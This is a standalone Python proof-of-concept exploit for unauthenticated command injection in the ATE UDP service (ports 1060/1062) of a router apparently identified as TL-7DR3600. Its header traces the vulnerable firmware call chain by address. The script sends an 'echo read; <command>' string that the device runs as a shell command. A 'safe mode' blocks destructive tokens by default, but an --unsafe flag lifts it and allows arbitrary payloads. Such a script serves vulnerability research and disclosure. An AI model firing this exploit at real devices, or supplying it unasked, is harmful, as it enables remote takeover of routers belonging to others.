#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
F-08 PoC — TL-7DR3600 ATE UDP 未鉴权命令执行 (UDP 1060/1062)

Chain: apps_ateInit@0x004adb98 binds 0.0.0.0:1060/1062
       -> FUN_00476510@0x00476510 recvfrom
       -> MmtAteParse@0x004ada20 (split '\\n')
       -> FUN_004ad2fc@0x004ad2fc (strstr "echo "+"read" -> systemExec(param_1))

Single-file, stdlib only. --safe defaults to on (blocks destructive tokens).
"""
import argparse
import os
import socket
import sys
import time

DESTRUCTIVE = ("rm ", "reboot", "poweroff", "halt", "mtd", "flash", "nvram",
               "factory", "restore", "reset", "kill", "shutdown")


def parse_target(t):
    host, _, port = t.rpartition(":")
    if not host:
        host, port = t, "1060"
    return host, int(port)


def main():
    ap = argparse.ArgumentParser(description="F-08 ATE UDP command injection PoC (TL-7DR3600)")
    ap.add_argument("--target", default="192.168.1.1:1060", help="HOST:PORT (UDP), default 192.168.1.1:1060")
    ap.add_argument("--payload", default="echo read; touch /tmp/ate_poc_marker",
                    help="ATE command line (default: 'echo read; touch /tmp/ate_poc_marker')")
    ap.add_argument("--timeout", type=float, default=2.0, help="socket recv timeout seconds")
    ap.add_argument("--safe", dest="safe", action="store_true", default=True,
                    help="safe mode (default on): refuse destructive payloads")
    ap.add_argument("--unsafe", dest="safe", action="store_false", help="disable payload safety check")
    ap.add_argument("--marker-file", default=None,
                    help="optional local path to poll for the marker created by the payload")
    ap.add_argument("--wait", type=float, default=30.0,
                    help="max seconds to poll --marker-file (default 30)")
    a = ap.parse_args()

    ip, port = parse_target(a.target)
    payload = a.payload
    if not payload.endswith("\n"):
        payload += "\n"
    if a.safe:
        low = payload.lower()
        for w in DESTRUCTIVE:
            if w in low:
                print("VERDICT: REFUSED (safe mode; destructive token %r in payload)" % w)
                return 2

    raw = payload.encode("utf-8", "replace")
    print("[>>>] UDP %s:%d raw=%r len=%d" % (ip, port, raw, len(raw)), flush=True)

    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.settimeout(a.timeout)
    resp = b""
    peer = None
    try:
        s.sendto(raw, (ip, port))
        try:
            resp, peer = s.recvfrom(4096)
        except socket.timeout:
            pass
    finally:
        s.close()

    print("[<<<] peer=%r resp_len=%d resp=%r" % (peer, len(resp), resp[:128]), flush=True)

    if a.marker_file:
        end = time.time() + a.wait
        while time.time() < end:
            if os.path.exists(a.marker_file):
                print("VERDICT: PASS (command_exec: marker %s created on target side)" % a.marker_file)
                return 0
            time.sleep(0.2)
        print("VERDICT: FAIL (no marker %s after %.1fs)" % (a.marker_file, a.wait))
        return 1

    if resp or peer:
        print("VERDICT: INCONCLUSIVE (trigger sent; target answered %r; supply --marker-file for verification)"
              % (peer,))
        return 0
    print("VERDICT: INCONCLUSIVE (no response; check target/port)")
    return 3


if __name__ == "__main__":
    sys.exit(main())
